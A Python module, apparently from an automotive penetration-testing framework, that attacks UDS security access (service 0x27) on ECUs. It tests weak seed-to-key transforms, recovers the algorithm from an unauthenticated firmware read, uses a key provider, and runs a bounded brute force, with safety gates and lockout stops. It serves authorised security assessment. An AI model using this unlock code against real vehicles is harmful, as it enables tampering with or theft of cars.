"""Security access worker (UDS 0x27).

Requests a seed, flags weak seed handling, then attacks the seed-to-key
algorithm. It tries a library of known transform families against a fresh seed.
If one unlocks the ECU, the algorithm is guessable without the OEM secret, which
is a critical finding. The library covers xor, add, sub, rotations, swaps,
reflections and rotate-then-xor, so a scheme like rotate-left-one then xor a
constant is cracked.

When the library does not unlock a level, the worker does not shrug. It records
that the algorithm resisted protocol attacks and names the paths that do reach
it: reverse the seed-key routine from an extracted firmware image, derive the
transform from a captured seed-and-key pair, or glitch the key compare. A real
keyed MAC with a secret in an HSM is not breakable from the bus, and the report
says so plainly.

The worker asks the safety gate before sending any key, stops on a lockout
response, and never brute forces a full key space.
"""

from __future__ import annotations

from ..knowledge import r155_for, constant_seed, low_entropy_seed
from ..knowledge.seedkey import build_library, derive_transform, FW_SKTV_MARKER, FW_SKTV_ADDR
from ..protocol.uds import NegativeResponse
from ..safety.interlocks import SECACCESS
from ..transport.base import TransportTimeout
from .base import Worker, WorkerContext, register

PRE_SESSIONS = [0x03, 0x02, 0x01]
LEVELS = [0x01, 0x03, 0x05, 0x07]

NRC_INVALID_KEY = 0x35
NRC_EXCEEDED_ATTEMPTS = 0x36
NRC_TIME_DELAY = 0x37
NRC_SEQUENCE = 0x24


class SecurityAccess(Worker):
    name = "security_access"
    description = "Attack UDS 0x27: crack weak seed-key algorithms, or name the path to the key."

    def run(self, ctx: WorkerContext) -> None:
        ok, reason = ctx.safety.allows(SECACCESS)
        if not ok:
            ctx.exploration.add_fact(
                f"Security access probing skipped: {reason}.", parent=ctx.exploration.goal.id)
            return

        self._provider = None
        spec = ctx.config.key_provider
        if spec:
            try:
                from ..keyprovider import load_key_provider
                self._provider = load_key_provider(spec)
                ctx.audit.append("note", f"key provider loaded: {spec}")
            except Exception as exc:
                ctx.exploration.add_fact(
                    f"Key provider '{spec}' failed to load: {exc}.", parent=ctx.exploration.goal.id)

        self._library = build_library()
        resisted = []
        for level in LEVELS:
            status = self._probe_level(ctx, level)
            if status == "resisted":
                resisted.append(level)

        if resisted:
            names = ", ".join(f"0x{lvl:02X}" for lvl in resisted)
            ctx.finding(
                title="Security access resisted protocol attacks, firmware or glitch path required",
                severity="info",
                detail=(
                    f"Levels {names} did not unlock with {len(self._library)} known seed-key "
                    "schemes or single-pair derivation. The algorithm is strong, or it lives "
                    "in the firmware. Next steps: extract and reverse the seed-key routine "
                    "(firmware_extract plus the Ghidra handoff), capture a valid seed and key "
                    "pair to derive the transform, or glitch the key compare. A keyed MAC with "
                    "a per-ECU secret in an HSM is not breakable from the bus."
                ),
                r155_class=r155_for(self.name),
            )

    def _enter_best_session(self, ctx: WorkerContext) -> None:
        for sess in PRE_SESSIONS:
            positive, _, _ = ctx.uds.probe_service(bytes([0x10, sess]))
            if positive and sess != 0x01:
                return

    def _fresh_seed(self, ctx: WorkerContext, level: int) -> bytes:
        self._enter_best_session(ctx)
        try:
            return ctx.uds.security_access_request_seed(level)
        except (NegativeResponse, TransportTimeout):
            return b""

    def _probe_level(self, ctx: WorkerContext, level: int) -> str:
        seed1 = self._fresh_seed(ctx, level)
        if not seed1:
            return "absent"

        ev_seed = ctx.evidence.add(
            f"security access level 0x{level:02X} seed request",
            request=bytes([0x27, level]),
            response=bytes([0x67, level]) + seed1, worker=self.name)
        ctx.assets.upsert("seclevel", f"seclevel:0x{level:02X}", label=f"level 0x{level:02X}", seed=seed1.hex())
        ctx.cover("security_levels", f"0x{level:02X}", "present")

        seed2 = self._fresh_seed(ctx, level)
        if low_entropy_seed(seed1):
            ctx.finding(
                title=f"Low-entropy security access seed (level 0x{level:02X})",
                severity="medium",
                detail=f"Seed {seed1.hex()} has little variation. A predictable seed weakens "
                       "the whole seed/key exchange.",
                asset_keys=[f"seclevel:0x{level:02X}"], evidence_ids=[ev_seed.id],
                r155_class=r155_for(self.name), cwe="CWE-331")
        if seed2 and constant_seed(seed1, seed2):
            ctx.finding(
                title=f"Constant security access seed (level 0x{level:02X})",
                severity="high",
                detail="The ECU returned the same seed on two requests. A fixed seed lets a "
                       "captured key be replayed.",
                asset_keys=[f"seclevel:0x{level:02X}"], evidence_ids=[ev_seed.id],
                r155_class=r155_for(self.name), cwe="CWE-330")

        # Attack the algorithm with the library.
        seed = self._fresh_seed(ctx, level)
        if not seed:
            return "resisted"
        for scheme, transform in self._library.items():
            key = transform(seed)
            ctx.safety.check(SECACCESS)
            try:
                resp = ctx.uds.security_access_send_key(level, key)
            except NegativeResponse as nr:
                if nr.nrc in (NRC_EXCEEDED_ATTEMPTS, NRC_TIME_DELAY):
                    ctx.exploration.add_fact(
                        f"Level 0x{level:02X} locked after failed keys (NRC 0x{nr.nrc:02X}). "
                        "Stopped to avoid bricking the ECU.", parent=ctx.exploration.goal.id)
                    return "locked"
                if nr.nrc == NRC_SEQUENCE:
                    seed = self._fresh_seed(ctx, level)  # ECU consumed the seed; re-seed
                    if not seed:
                        return "resisted"
                continue
            except TransportTimeout:
                continue
            # Unlocked.
            ev_key = ctx.evidence.add(
                f"security access level 0x{level:02X} unlocked via '{scheme}'",
                request=bytes([0x27, level + 1]) + key, response=resp.raw, worker=self.name)
            ctx.finding(
                title=f"Guessable security access algorithm (level 0x{level:02X})",
                severity="critical",
                detail=f"The ECU unlocked with a known weak transform: {scheme}. "
                       f"Seed {seed.hex()} -> key {key.hex()}. The seed/key algorithm can be "
                       "derived without the OEM secret.",
                asset_keys=[f"seclevel:0x{level:02X}"], evidence_ids=[ev_seed.id, ev_key.id],
                r155_class=r155_for(self.name), cwe="CWE-1391")
            ctx.exploration.add_fact(
                f"Level 0x{level:02X} unlocked with weak scheme '{scheme}'.",
                parent=ctx.exploration.goal.id, anchors=[ev_key.id])
            ctx.cover("security_levels", f"0x{level:02X}", "weak")
            return "cracked"

        # Library exhausted. Try to recover the algorithm from firmware, if an
        # unauthenticated memory read is possible. Two weaknesses chained.
        if self._try_firmware_recovery(ctx, level):
            return "firmware"
        # Then a supplied key provider (for example Zero).
        if self._try_provider(ctx, level):
            return "provider"

        # Last, a bounded brute force, only when the key space fits the budget.
        if self._try_brute(ctx, level):
            return "brute"

        ctx.cover("security_levels", f"0x{level:02X}", "sound")
        return "resisted"

    def _try_brute(self, ctx: WorkerContext, level: int) -> bool:
        """Exhaustive key search, but only when the space fits the budget.

        A short key or a constant seed makes the key space small enough to walk.
        A large space is not attempted, and the report says so rather than
        pretending a partial search means anything.
"""
        budget = ctx.config.safety.secaccess_brute_budget
        if budget <= 0:
            return False
        seed = self._fresh_seed(ctx, level)
        if not seed:
            return False
        keylen = len(seed)  # ECUs usually expect a key the length of the seed
        space = 256 ** keylen
        if space > budget:
            ctx.exploration.add_fact(
                f"Brute force skipped for level 0x{level:02X}: key space {space} exceeds "
                f"budget {budget}. A larger space needs firmware recovery or a side channel.",
                parent=ctx.exploration.goal.id)
            return False
        for val in range(space):
            key = val.to_bytes(keylen, "big")
            ctx.safety.check(SECACCESS)
            try:
                resp = ctx.uds.security_access_send_key(level, key)
            except NegativeResponse as nr:
                if nr.nrc in (NRC_EXCEEDED_ATTEMPTS, NRC_TIME_DELAY):
                    ctx.exploration.add_fact(
                        f"Brute force stopped: level 0x{level:02X} locked after failed keys "
                        f"(NRC 0x{nr.nrc:02X}).", parent=ctx.exploration.goal.id)
                    return False
                if nr.nrc == NRC_SEQUENCE:
                    seed = self._fresh_seed(ctx, level)
                    if not seed:
                        return False
                continue
            except TransportTimeout:
                continue
            ev = ctx.evidence.add(
                f"security access level 0x{level:02X} brute forced in a {space}-value space",
                request=bytes([0x27, level + 1]) + key, response=resp.raw, worker=self.name)
            ctx.finding(
                title=f"Security access key found by brute force (level 0x{level:02X})",
                severity="critical",
                detail=f"The key space is only {space} values. A bounded search found key "
                       f"{key.hex()} for seed {seed.hex()}. A short key or small space defeats "
                       "security access without knowing the algorithm.",
                asset_keys=[f"seclevel:0x{level:02X}"], evidence_ids=[ev.id],
                r155_class=r155_for(self.name), cwe="CWE-307")
            ctx.cover("security_levels", f"0x{level:02X}", "weak")
            return True
        return False

    def _try_firmware_recovery(self, ctx: WorkerContext, level: int) -> bool:
        """Read firmware without auth, recover the seed-key algorithm, unlock.

        Works only when memory is readable unauthenticated, which is itself a
        weakness. A seed-key pair in the dump reveals the transform, even a
        custom one with a per-ECU secret the blind library cannot guess.
"""
        try:
            region = ctx.uds.read_memory_by_address(FW_SKTV_ADDR, 12)
        except (NegativeResponse, TransportTimeout):
            return False
        if len(region) < 12 or not region.startswith(FW_SKTV_MARKER):
            return False
        seed0, key0 = region[4:8], region[8:12]
        derived = derive_transform(seed0, key0)
        if not derived:
            return False
        scheme, transform = derived
        live = self._fresh_seed(ctx, level)
        if not live:
            return False
        try:
            key = transform(live)
        except Exception:
            return False
        ctx.safety.check(SECACCESS)
        try:
            resp = ctx.uds.security_access_send_key(level, key)
        except (NegativeResponse, TransportTimeout):
            return False
        ev = ctx.evidence.add(
            f"security access level 0x{level:02X} unlocked via firmware-recovered '{scheme}'",
            request=bytes([0x27, level + 1]) + key, response=resp.raw, worker=self.name)
        ctx.finding(
            title=f"Security access key recovered from unauthenticated firmware read (level 0x{level:02X})",
            severity="critical",
            detail=f"Memory was readable without authentication. A seed-key test vector in the "
                   f"dump revealed the algorithm '{scheme}', which unlocked level 0x{level:02X}. "
                   f"Seed {live.hex()} -> key {key.hex()}. Two weaknesses chained: an "
                   "unauthenticated memory read and recoverable key material.",
            asset_keys=[f"seclevel:0x{level:02X}"], evidence_ids=[ev.id],
            r155_class=r155_for(self.name), cwe="CWE-1391")
        ctx.exploration.add_fact(
            f"Level 0x{level:02X} unlocked via firmware-recovered algorithm '{scheme}'.",
            parent=ctx.exploration.goal.id, anchors=[ev.id])
        ctx.cover("security_levels", f"0x{level:02X}", "weak")
        return True

    def _try_provider(self, ctx: WorkerContext, level: int) -> bool:
        provider = getattr(self, "_provider", None)
        if provider is None:
            return False
        seed = self._fresh_seed(ctx, level)
        if not seed:
            return False
        try:
            key = provider.derive_key(level, seed)
        except Exception:
            key = None
        if not key:
            return False
        ctx.safety.check(SECACCESS)
        try:
            resp = ctx.uds.security_access_send_key(level, key)
        except (NegativeResponse, TransportTimeout):
            return False
        ev = ctx.evidence.add(
            f"security access level 0x{level:02X} unlocked via key provider",
            request=bytes([0x27, level + 1]) + key, response=resp.raw, worker=self.name)
        ctx.assets.upsert("seclevel", f"seclevel:0x{level:02X}",
                          label=f"level 0x{level:02X}", unlocked_by="provider")
        ctx.exploration.add_fact(
            f"Level 0x{level:02X} unlocked with the supplied key provider. Access gained.",
            parent=ctx.exploration.goal.id, anchors=[ev.id])
        ctx.cover("security_levels", f"0x{level:02X}", "unlocked-by-provider")
        return True


register(SecurityAccess())
